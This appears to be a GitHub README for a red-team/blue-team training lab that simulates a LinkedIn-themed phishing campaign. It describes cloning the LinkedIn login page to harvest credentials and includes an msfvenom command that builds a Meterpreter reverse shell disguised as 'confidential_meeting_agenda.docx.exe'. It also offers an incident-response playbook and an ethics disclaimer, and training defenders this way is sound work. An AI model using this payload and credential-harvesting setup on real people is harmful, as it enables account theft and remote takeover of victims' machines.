
# 🧠 Phishing Simulation Lab – LinkedIn-Themed Credential & Payload Delivery

> 🚨 For educational purposes only. This project demonstrates how social engineering and phishing payload delivery can be used in a red team lab or cybersecurity training environment. Blue teamers can use this to practice incident detection, response, and mitigation steps.

---

## 📌 Overview

This simulation replicates a **realistic phishing attack** designed to look like a LinkedIn security notice. The email redirects victims to a fake **LinkedIn login page** created with the **Social Engineering Toolkit (SET)** and delivers a disguised `.exe` payload with a **reverse shell** embedded.

---

## 🎯 Objectives

- **Red Team Goal**: Test social engineering effectiveness and payload delivery via phishing.
- **Blue Team Goal**: Detect, analyze, and respond to phishing and reverse shell behavior.

---

## 🛠️ Tools Used

| Tool | Purpose |
|------|---------|
| Social Engineering Toolkit (SET) | Clone LinkedIn login page |
| MSFvenom | Generate reverse shell payload |
| Apache2 | Host fake login page |
| Metasploit | Handle reverse shell |
| ngrok (optional) | Port forwarding for external testing |

---

## 🧪 Attack Simulation Flow

1. **Phishing Email Sent**
   - A well-crafted phishing email is sent, mimicking a LinkedIn alert.
   - Title: `"Confidential Meeting Agenda.docx.exe"`
   - Explanation: Victims see `.docx` and assume it's a document, not realising `.exe` is the actual file extension.

2. **Victim Clicks Link**
   - Redirects to a fake LinkedIn login page hosted by SET.
   - If credentials are entered, they’re captured and logged.

3. **Payload Execution**
   - The `.exe` file (reverse shell) runs in the background when opened.
   - Attacker gains shell access via Metasploit or Netcat listener.

---

## 📁 File Breakdown

| File | Purpose |
|------|---------|
| `confidential_meeting_agenda.docx.exe` | Reverse shell payload disguised as a document |
| `index.html` | Fake LinkedIn login page |
| `ngrok` or `apache2` | Tunnels or serves phishing page externally |
| `msf_handler.rc` | Auto-starts Metasploit handler |

---

## 🧑‍💻 Payload Generation

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=YOUR_IP LPORT=4444 -f exe > confidential_meeting_agenda.docx.exe
````

*Note*: The `.docx.exe` naming abuses **Windows’ default behaviour of hiding file extensions**, tricking users into thinking it's a harmless document.

---

## 🧠 Why `.docx.exe`?

Many users:

* Don’t see `.exe` due to Windows hiding known extensions.
* Think it's a Word document.
* Fall for double-extension tricks like `file.docx.exe`.

This makes `.docx.exe` **extremely deceptive** in phishing campaigns.

---

## 🧑‍💼 Blue Team Incident Response Exercise

**Question for Blue Teamers**:
*"How would you handle this incident if it were reported in your SOC?"*

### 🔍 Recommended Playbook Steps:

1. **User Report Triage**

   * Confirm the suspicious email and malicious file.

2. **Network Isolation**

   * Quarantine infected endpoint to contain spread.

3. **Credential Audit**

   * Reset any credentials entered on the fake page.

4. **Log Analysis**

   * Review Sysmon logs, PowerShell history, DNS queries.

5. **IOC Hunting**

   * Search for hashes, domains, IPs related to payload.

6. **Reverse Shell Detection**

   * Use behavioral detection, EDR tools, or YARA rules.

7. **Post-Incident Reporting**

   * Document timeline, root cause, response taken, lessons learned.

---

## 📚 Learnings

This lab teaches:

* Human-layer social engineering techniques
* File naming obfuscation
* Reverse shell basics
* Web-based credential harvesting
* Blue team detection and playbook design

---

## 🚨 Ethical Disclaimer

This project is for **educational** and **defensive training** only.
Never use these methods in real-world environments or without **explicit permission**.
Offensive security must always follow ethical hacking standards and legal guidelines.

---

## 📸 Screenshots
> Add a few redacted screenshots here:

* Fake LinkedIn login
* Payload running
* Metasploit shell session
* Credential capture logs
<img width="1919" height="888" alt="Screenshot 2025-08-19 235854" src="https://github.com/user-attachments/assets/c6c6c49a-32dd-40db-a75e-fab7c377ea3c" />
<img width="1503" height="819" alt="Screenshot 2025-08-20 010315" src="https://github.com/user-attachments/assets/65ca8f9a-1531-4bcc-8b49-0f63514ce720" />
<img width="1258" height="422" alt="Screenshot 2025-08-20 000047" src="https://github.com/user-attachments/assets/3b91ec6a-41f9-4623-8755-97b6862d9896" />
<img width="1919" height="908" alt="Screenshot 2025-08-20 000741" src="https://github.com/user-attachments/assets/511b2470-3eb1-4c7b-bb1d-8ec7b57796bf" />
---


## 🤝 Credits

Built by [Emmanuel Adegbite (Cybernuel)](https://github.com/Cybernuel)
🔗 [LinkedIn](https://linkedin.com/in/thedamilare)

---

## 🛡️ Blue Team Challenge

> How would you build detection rules, alerting, and response automation for this kind of attack?

Contribute your blue team playbook or detection logic by creating a PR or issue!


